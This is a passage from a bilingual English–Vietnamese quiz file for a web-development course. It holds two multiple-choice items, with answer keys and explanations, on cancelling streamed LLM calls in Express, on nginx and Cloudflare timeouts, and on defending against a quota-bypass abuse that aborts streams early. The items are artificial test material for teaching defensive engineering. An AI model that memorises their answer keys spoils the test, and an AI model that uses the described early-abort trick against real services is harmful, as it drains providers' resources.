            "question": "On Express 5 (with app.use(express.json())), a developer hooks req.on('close', () => upstreamAbort.abort()) inside POST /api/chat. Immediately, EVERY healthy chat request aborts before the first token arrives! They switch to res.on('close') + !res.writableEnded and pass AbortSignal.any([clientAbort.signal, AbortSignal.timeout(90_000), shutdownAbort.signal]) to both SDKs, then notice two surprises: (1) on mid-stream abort, OpenAI's for-await loop exits cleanly without entering catch while Anthropic's messages.stream() throws APIUserAbortError; (2) behind nginx (where an old copied config set proxy_ignore_client_abort on), closing the browser tab still leaves the backend running a zombie stream until completion. What explains all three behaviors?|||Trên Express 5 (có app.use(express.json())), một lập trình viên gắn req.on('close', () => upstreamAbort.abort()) trong route POST /api/chat. Lập tức MỌI request chat khoẻ mạnh đều bị huỷ trước khi token đầu tiên kịp về! Họ đổi sang res.on('close') + !res.writableEnded rồi truyền AbortSignal.any([clientAbort.signal, AbortSignal.timeout(90_000), shutdownAbort.signal]) xuống cả hai SDK, và gặp tiếp hai bất ngờ: (1) khi huỷ giữa stream, vòng for-await của OpenAI thoát êm không nhảy vào catch trong khi messages.stream() của Anthropic ném APIUserAbortError; (2) chạy sau nginx (nơi một đoạn cấu hình chép cũ đang bật proxy_ignore_client_abort on), đóng tab trình duyệt vẫn để backend chạy zombie stream tới lúc xong. Điều gì giải thích cả ba hiện tượng này?",
            "options": [
              "express.json() closes the TCP response socket right after parsing JSON; both SDKs should throw identical AbortError exceptions so OpenAI's silent exit means the signal was ignored; and nginx needs proxy_ignore_client_abort on kept enabled so client disconnects forward faster.|||express.json() tự đóng socket response TCP ngay sau khi parse xong JSON; cả hai SDK đáng lẽ phải ném cùng một lỗi AbortError nên OpenAI thoát êm nghĩa là đã phớt lờ signal; và nginx cần giữ nguyên proxy_ignore_client_abort on để đẩy tín hiệu ngắt đi nhanh hơn.",
              "express.json() finishes reading the POST body so req emits 'close' on healthy requests (use res.on('close') + !res.writableEnded); OpenAI's for-await exits silently on mid-stream abort (check signal.aborted) while Anthropic's messages.stream() throws APIUserAbortError; and nginx's default is proxy_ignore_client_abort off (setting on creates the zombie stream).|||express.json() đọc xong body POST nên req phát 'close' trên chính request khoẻ (dùng res.on('close') + !res.writableEnded); for-await OpenAI thoát êm khi huỷ giữa stream (kiểm signal.aborted) còn messages.stream() Anthropic ném APIUserAbortError; và mặc định nginx là proxy_ignore_client_abort off (bật on mới tạo ra zombie stream).",
              "The bug comes from combining AbortSignal.any() instead of polling the deprecated req.aborted flag; OpenAI never supports cancellation once HTTP 200 headers arrive from the model, and only WebSockets can detect a closed browser tab when running behind nginx.|||Lỗi phát sinh do gộp tín hiệu bằng AbortSignal.any() thay vì dùng cờ req.aborted cũ; OpenAI không bao giờ hỗ trợ huỷ sau khi header HTTP 200 đã về từ model, và chỉ có WebSocket mới phát hiện được tab trình duyệt bị đóng khi chạy sau nginx.",
              "res.on('close') only fires after res.end() succeeds and never on premature disconnects, so backends must poll req.complete inside setInterval every 50 ms; meanwhile, setting proxy_buffering off in nginx automatically overrides proxy_ignore_client_abort on.|||res.on('close') chỉ nổ sau khi res.end() xong chứ không nổ khi khách ngắt giữa chừng, nên backend phải kiểm req.complete trong setInterval mỗi 50 ms; đồng thời bật proxy_buffering off trong nginx tự động ghi đè proxy_ignore_client_abort on."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is correct: (1) on Node.js + Express 5 with express.json(), the IncomingMessage readable stream (req) finishes reading the JSON body before your route handler runs, so req emits 'close' on completely healthy POST requests (proved live in Lesson 3.4 Demo 3). Listening to res.on('close') and checking !res.writableEnded reliably detects a premature client disconnect (whereas req.aborted has been deprecated since Node 17). (2) In openai 5.23.2 (Stream.fromSSEResponse), an AbortError mid-stream causes the async iterator to return silently without throwing (it only throws APIUserAbortError if aborted before headers arrive), so backend code MUST check upstreamSignal.aborted after the for-await loop — otherwise you falsely think the stream ended normally! In @anthropic-ai/sdk 1.15.0, messages.stream(..., { signal }) rejects inside for-await with Anthropic.APIUserAbortError. (3) nginx's default is proxy_ignore_client_abort off — zombies appear here specifically because someone turned on proxy_ignore_client_abort on, causing nginx to swallow the browser disconnect and keep reading Express until completion; restoring/keeping proxy_ignore_client_abort off lets the close propagate to Express so backend aborts the LLM call. A is the most tempting wrong option: its trap is reversing the meaning of proxy_ignore_client_abort on/off (on IGNORES client aborts, causing zombies) and misreading OpenAI's silent mid-stream exit as an ignored signal.|||B đúng: (1) trên Node.js + Express 5 có express.json(), luồng đọc IncomingMessage (req) đọc xong body JSON trước khi vào handler, nên req phát sự kiện 'close' ngay trên chính request POST khoẻ mạnh (đã chạy chứng minh trực tiếp ở Bài 3.4 Demo 3). Gắn res.on('close') kèm kiểm tra !res.writableEnded mới bắt đúng việc khách ngắt kết nối sớm (còn req.aborted đã bị lỗi thời từ Node 17). (2) Trong openai 5.23.2 (Stream.fromSSEResponse), khi bị abort giữa luồng, bộ lặp bất đồng bộ trả về êm không ném ngoại lệ (chỉ ném APIUserAbortError nếu huỷ trước khi nhận header), nên code backend BẮT BUỘC kiểm tra upstreamSignal.aborted ngay sau vòng for-await — nếu không sẽ tưởng nhầm stream đã xong bình thường! Ngược lại, messages.stream(..., { signal }) của @anthropic-ai/sdk 1.15.0 ném Anthropic.APIUserAbortError ngay trong for-await. (3) Mặc định của nginx là proxy_ignore_client_abort off — zombie stream chỉ xuất hiện ở đây vì ai đó đã bật proxy_ignore_client_abort on, khiến nginx nuốt tín hiệu khách đóng tab và giữ nguyên kết nối tới Express; trả về và giữ proxy_ignore_client_abort off giúp tín hiệu ngắt truyền xuống Express để cắt lời gọi LLM. A là bẫy dễ chọn nhầm nhất: nó đánh tráo ngược nghĩa của proxy_ignore_client_abort on/off (bật on là PHỚT LỜ việc khách huỷ, gây zombie) và hiểu nhầm việc OpenAI thoát êm là không nhận tín hiệu huỷ."
          },
          {
            "question": "During Lab 3's security audit (OWASP LLM10 Unbounded Consumption) on LabFlow's VPS behind Cloudflare (where long idle requests risk HTTP 524), an attacker sends repeated long prompts and aborts each stream after 10 chunks — right before event: done. Because the naive backend only updates the daily token ledger inside done, the ledger stays at 0/120 tokens (Lesson 3.4 Demo 4) while the attacker drains unlimited tokens and leaks active stream slots + heartbeat timers. Meanwhile, a teammate claims setting nginx proxy_read_timeout 60s enforces a hard 60-second total cap on every stream even while sending : ping every 15 seconds. What is the right fix and the true boundary of these timers?|||Trong buổi kiểm toán bảo mật Lab 3 (OWASP LLM10 — tiêu thụ không giới hạn) trên VPS LabFlow đứng sau Cloudflare (nơi request đứng im lâu có nguy cơ bị cắt HTTP 524), một kẻ xấu gửi lặp lại nhiều prompt dài rồi huỷ từng stream sau 10 chunk — ngay trước event: done. Vì backend ngây thơ chỉ ghi sổ hạn mức token ngày bên trong nhánh done, sổ ghi cứ đứng yên ở 0/120 token (Bài 3.4 Demo 4) trong khi kẻ xấu rút token vô hạn và làm rò rỉ slot đồng thời + timer nhịp tim. Trong khi đó, một bạn khẳng định đặt nginx proxy_read_timeout 60s sẽ chặn tổng thời lượng cứng tối đa 60 giây cho mọi stream ngay cả khi vẫn gửi : ping mỗi 15 giây. Cách sửa đúng và ranh giới thật sự của các mốc thời gian này là gì?",
            "options": [
              "Keep token accounting inside event: done so cancelled turns are never over-counted, release concurrency slots inside finally, and keep nginx proxy_read_timeout 60s as the hard 60-second cap on total stream lifetime.|||Giữ phần cộng sổ token trong event: done để không tính dư các lượt bị huỷ, chỉ nhả slot đồng thời trong finally, và giữ nginx proxy_read_timeout 60s làm trần tổng thời lượng cứng 60 giây cho cả stream.",
              "Pre-estimate input tokens and record input + emitted output plus clear heartbeats and release slots inside finally, then rely on nginx proxy_read_timeout 60s alone to cap total stream duration at 60 seconds while sending : ping every 15 seconds.|||Ước lượng sẵn input token rồi trong finally cộng sổ input + output đã phát, dọn nhịp tim và nhả slot, sau đó chỉ cần dựa vào nginx proxy_read_timeout 60s để chặn tổng thời lượng stream tối đa 60 giây trong khi vẫn gửi : ping mỗi 15 giây.",
              "Enforce a hard total duration cap with AbortSignal.timeout(...) and send : ping heartbeats so the wire stays active past idle proxy thresholds, while recording usage and releasing concurrency slots only inside event: done and catch (skipping finally).|||Đặt trần tổng thời lượng cứng bằng AbortSignal.timeout(...) và gửi nhịp tim : ping để luồng luôn có byte đều qua ngưỡng im lặng của proxy, nhưng chỉ ghi sổ usage và nhả slot đồng thời bên trong event: done và catch (bỏ qua finally).",
              "Pre-estimate input tokens and inside finally clear heartbeats, release slots, and record real usage or estimated input + emitted output (providers typically still bill prefilled input and generated output); : ping keeps bytes flowing to avoid idle-timeout cutoffs (exact Cloudflare 524 limit depends on plan) and resets proxy_read_timeout, while only AbortSignal.timeout() caps total duration.|||Ước lượng sẵn input và trong finally luôn dọn nhịp tim, nhả slot, cộng usage thật hoặc input + output đã phát (hãng thường vẫn tính input đã prefill và output đã sinh); : ping giữ luồng có byte đều để tránh bị coi là im lặng quá ngưỡng (mốc HTTP 524 phụ thuộc gói Cloudflare) và đặt lại proxy_read_timeout, nên chỉ AbortSignal.timeout() chặn tổng thời lượng."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is correct: (1) closing the Cancel-to-Bypass-Quota pattern (an OWASP LLM10 Unbounded Consumption abuse, verified in Lesson 3.4 Demo 4 where the vulnerable ledger stayed at 0/120 tokens vs 102/120 with finally accounting, and Lab 3 Case 7) requires estimating input tokens before calling upstream and running ALL cleanup + accounting inside finally — clearInterval(heartbeat), releaseSlot(), and recordUsage() using real usage if available or estimated input + emitted output when aborted early (mid-stream aborts lose OpenAI's final usage chunk and Anthropic's message_delta output count, while providers typically still bill prefilled input and already-generated output; check each provider's billing docs for exact policy). In multi-turn chat, also mark or drop truncated assistant turns — and drop incomplete tool_use/tool_calls turns completely — so next-turn history stays valid. (2) Keep the three timers distinct: periodic : ping heartbeats keep bytes flowing regularly so proxies/CDNs do not treat the stream as idle past their read threshold (exact Cloudflare HTTP 524 cutoffs depend on the Cloudflare plan; cuongthai.com observed ~100–125 s); nginx proxy_read_timeout bounds only the silence gap between two consecutive reads (NOT total duration), so sending : ping every 15 seconds keeps resetting proxy_read_timeout 60s indefinitely until finally clears the timer; therefore you MUST use AbortSignal.timeout(...) in Express as the hard total-duration ceiling. B is the most tempting wrong option: it fixes quota accounting and cleanup in finally accurately, yet falls for the classic timer trap of expecting proxy_read_timeout 60s to stop a stream that emits : ping every 15 seconds.|||D đúng: (1) khoá lỗ hổng huỷ trước done để trốn hạn mức (một dạng lạm dụng thuộc OWASP LLM10 Unbounded Consumption, đã kiểm chứng ở Bài 3.4 Demo 4 nơi sổ dễ tổn thương đứng yên ở 0/120 token so với 102/120 khi ghi trong finally, và Lab 3 Case 7) đòi hỏi ước lượng sẵn input token trước khi gọi upstream và đặt TOÀN BỘ phần dọn dẹp + cộng sổ trong khối finally — clearInterval(heartbeat), nhả slot đồng thời và ghi sổ token (dùng usage thật nếu đã nhận, nếu huỷ sớm thì dùng ước lượng input + output đã phát vì huỷ giữa chừng làm mất khung usage cuối của OpenAI và số output trong message_delta của Anthropic, trong khi nhà cung cấp thường vẫn tính tiền phần input đã prefill và output đã sinh; hãy đối chiếu trang giá/billing chính thức của từng hãng). Đồng thời khi lưu lịch sử cho lượt sau, cần gắn nhãn hoặc bỏ lượt assistant cụt và bỏ hẳn lượt gọi tool (tool_use/tool_calls) dở dang để không làm vỡ mảng messages. (2) Phân biệt rõ ba mốc thời gian: nhịp tim : ping định kỳ giữ cho luồng có byte đều nên tránh bị proxy/CDN coi là im lặng quá ngưỡng (ngưỡng cắt HTTP 524 chính xác phụ thuộc gói Cloudflare; trên cuongthai.com ghi nhận khoảng ~100–125 giây); nginx proxy_read_timeout chỉ giới hạn khoảng lặng giữa hai lần đọc liên tiếp (KHÔNG phải tổng thời lượng), nên gửi : ping mỗi 15 giây sẽ liên tục đặt lại proxy_read_timeout 60s vô hạn tới khi finally dừng timer; do đó bắt buộc dùng AbortSignal.timeout(...) trong Express làm trần tổng thời lượng cứng. B là bẫy hấp dẫn nhất: nó sửa đúng phần cộng sổ và dọn dẹp trong finally, nhưng lại dính bẫy kinh điển khi tin proxy_read_timeout 60s sẽ cắt được stream vẫn phát : ping mỗi 15 giây."
          }
        ]
      },
    },
  ],
};
